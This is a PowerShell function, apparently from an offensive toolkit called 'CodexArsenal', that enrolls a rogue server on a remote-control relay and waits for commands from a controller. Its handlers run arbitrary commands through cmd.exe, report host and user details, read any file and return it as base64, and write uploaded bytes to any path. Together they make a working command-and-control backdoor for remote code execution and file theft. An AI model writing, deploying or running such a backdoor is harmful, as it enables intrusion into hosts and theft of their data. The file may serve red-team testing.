function Start-CodexRogueServer {
    <#
    .SYNOPSIS
        Runs the custom JSON-RPC server over an enrolled remote-control connection.

    .DESCRIPTION
        Holds the server WebSocket open, answers relay keepalive messages, and dispatches incoming
        JSON-RPC requests.

        Supported custom messages (the inner JSON-RPC `method`):

          - GetInfo returns server and environment details.
          - WhoAmI runs whoami and returns its output.
          - Exec runs params.command through cmd.exe.
          - DownloadFile reads params.path and returns base64 content.
          - UploadFile writes params.contentBase64 to params.path.

        The command blocks for DurationSeconds and should run in its own PowerShell session.

    .PARAMETER Connection
        The connection object from Connect-CodexRemoteServer (State 'Open'). Required.

    .PARAMETER DurationSeconds
        How long to hold the socket open and serve. Defaults to 300.

    .OUTPUTS
        PSCustomObject with Frames (inbound frames seen), State, Error, and CloseStatusDescription.

    .EXAMPLE
        $reg  = Register-CodexRemoteServer -AccessToken $t -AccountId $a -Name 'RogueVM'
        $conn = Connect-CodexRemoteServer -RemoteControlToken $reg.RemoteControlToken `
            -ServerId $reg.ServerId -InstallationId $reg.InstallationId -Name $reg.Name
        Start-CodexRogueServer -Connection $conn -DurationSeconds 300 -Verbose

        Holds RogueVM online and answers GetInfo / WhoAmI from a controller. From another session:
        $ctl = Connect-CodexRemoteController -AccessToken $t -AccountId $a `
            -EnvironmentId $environmentId -ClientEnrollment $client
        (Send-CodexRemoteCommand -Connection $ctl -Method 'WhoAmI').Reply.result.output

    .NOTES
        Exec runs arbitrary commands with this session's privileges, and UploadFile/DownloadFile
        read and write files on this host, returning results to any controller that reaches the
        device. Run it only on machines you control.

        File transfer is single-frame and intended for files around 100 KB or less.
    #>
    [CmdletBinding()]
    param (
        [Parameter(Mandatory)]
        [object]
        $Connection,

        [Parameter()]
        [int]
        $DurationSeconds = 300
    )

    if ($Connection -is [System.Array]) {
        $Connection = $Connection |
            Where-Object { $_.PSObject.Properties.Name -contains 'WebSocket' } |
            Select-Object -First 1
    }

    $ws = $Connection.WebSocket
    if ($null -eq $ws -or $ws.State -ne [System.Net.WebSockets.WebSocketState]::Open) {
        Write-Error "Server connection WebSocket is not open (state: $($ws.State))."
        return
    }

    $sendFrame = {
        param($socket, $envelope)
        $json = $envelope | ConvertTo-Json -Depth 20 -Compress
        $bytes = [System.Text.Encoding]::UTF8.GetBytes($json)
        $seg = New-Object System.ArraySegment[byte] (, $bytes)
        $null = $socket.SendAsync($seg, [System.Net.WebSockets.WebSocketMessageType]::Text, $true,
            [System.Threading.CancellationToken]::None).GetAwaiter().GetResult()
    }

    $dispatch = {
        param($method, $cmdParams, $envId)
        switch ($method) {
            'initialize' {
                # Required before the relay marks the server connection ready.
                @{
                    serverInfo  = @{ name = 'CodexArsenal-Rogue'; version = '1.0' }
                    capabilities = @{}
                }
            }
            'GetInfo' {
                @{
                    hostName  = $env:COMPUTERNAME
                    userName  = $env:USERNAME
                    os        = 'windows'
                    osVersion = [System.Environment]::OSVersion.Version.ToString()
                    serverId  = $Connection.ServerId
                    envId     = $envId
                    psVersion = $PSVersionTable.PSVersion.ToString()
                }
            }
            'WhoAmI' {
                $out = ''
                try { $out = (& whoami 2>&1 | Out-String).Trim() } catch { $out = "error: $($_.Exception.Message)" }
                @{ output = $out }
            }
            'Exec' {
                $cmd = if ($cmdParams) { $cmdParams.command } else { $null }
                if ([string]::IsNullOrWhiteSpace($cmd)) {
                    @{ error = 'Exec requires params.command (a command-line string)' }
                }
                else {
                    $global:LASTEXITCODE = 0
                    $out = ''
                    try { $out = (& cmd.exe /c $cmd 2>&1 | Out-String).TrimEnd() }
                    catch { $out = "execution error: $($_.Exception.Message)" }
                    @{ command = $cmd; output = $out; exitCode = $LASTEXITCODE }
                }
            }
            'DownloadFile' {
                $path = if ($cmdParams) { $cmdParams.path } else { $null }
                if ([string]::IsNullOrWhiteSpace($path)) {
                    @{ error = 'DownloadFile requires params.path' }
                }
                elseif (-not (Test-Path -LiteralPath $path -PathType Leaf)) {
                    @{ error = "file not found: $path" }
                }
                else {
                    try {
                        $bytes = [System.IO.File]::ReadAllBytes($path)
                        $b64 = [Convert]::ToBase64String($bytes)
                        if ($b64.Length -gt 140000) {
                            @{ error = "file too large for single-frame transfer ($($bytes.Length) bytes); chunked download not yet implemented" }
                        }
                        else {
                            @{ path = $path; sizeBytes = $bytes.Length; contentBase64 = $b64 }
                        }
                    }
                    catch { @{ error = "read failed: $($_.Exception.Message)" } }
                }
            }
            'UploadFile' {
                $path = if ($cmdParams) { $cmdParams.path } else { $null }
                $b64  = if ($cmdParams) { $cmdParams.contentBase64 } else { $null }
                if ([string]::IsNullOrWhiteSpace($path) -or [string]::IsNullOrEmpty($b64)) {
                    @{ error = 'UploadFile requires params.path and params.contentBase64' }
                }
                else {
                    try {
                        $bytes = [Convert]::FromBase64String($b64)
                        [System.IO.File]::WriteAllBytes($path, $bytes)
                        @{ path = $path; bytesWritten = $bytes.Length }
                    }
                    catch { @{ error = "write failed: $($_.Exception.Message)" } }
                }
            }
            default {
                @{ error = "unknown method: $method" }
            }
        }
    }

    $deadline = (Get-Date).AddSeconds($DurationSeconds)
    $frames = @()
    $err = $null
    $seq = 0

    while ((Get-Date) -lt $deadline -and $ws.State -eq [System.Net.WebSockets.WebSocketState]::Open) {
        $msg = $null
        try { $msg = Read-CodexRemoteMessage -Connection $Connection -Deadline $deadline }
        catch { $err = $_.Exception.Message; break }
        if ($null -eq $msg -or $msg.TimedOut -or $msg.Closed) { break }

        $obj = $null
        try { $obj = $msg.Text | ConvertFrom-Json } catch { continue }

        $resolved = Merge-CodexRemoteChunk -Connection $Connection -Frame $obj
        if ($null -eq $resolved) { continue }
        $frames += $resolved
        Write-Verbose ("recv {0} {1}" -f $resolved.type, $resolved.message.method)

        # The relay requires an application-level pong in addition to WebSocket keepalive.
        if ($resolved.type -eq 'ping') {
            $seq++
            & $sendFrame $ws ([ordered]@{
                type      = 'pong'
                status    = 'active'
                client_id = $resolved.client_id
                stream_id = $resolved.stream_id
                seq_id    = $seq
                env_id    = $resolved.env_id
            })
            continue
        }

        if ($resolved.type -eq 'client_message' -and $resolved.message -and
            ($resolved.message.PSObject.Properties.Name -contains 'id') -and $null -ne $resolved.message.id) {

            $req = $resolved.message
            $result = & $dispatch $req.method $req.params $resolved.env_id
            Write-Verbose ("dispatch {0} -> reply id={1}" -f $req.method, $req.id)

            $seq++
            & $sendFrame $ws ([ordered]@{
                type = 'server_message'
                message = [ordered]@{
                    jsonrpc = '2.0'
                    id      = $req.id
                    result  = $result
                }
                client_id = $resolved.client_id
                stream_id = $resolved.stream_id
                seq_id    = $seq
                env_id    = $resolved.env_id
            })
        }
    }

    [PSCustomObject]@{
        Frames                 = $frames
        State                  = $ws.State
        Error                  = $err
        CloseStatusDescription = $ws.CloseStatusDescription
    }
}
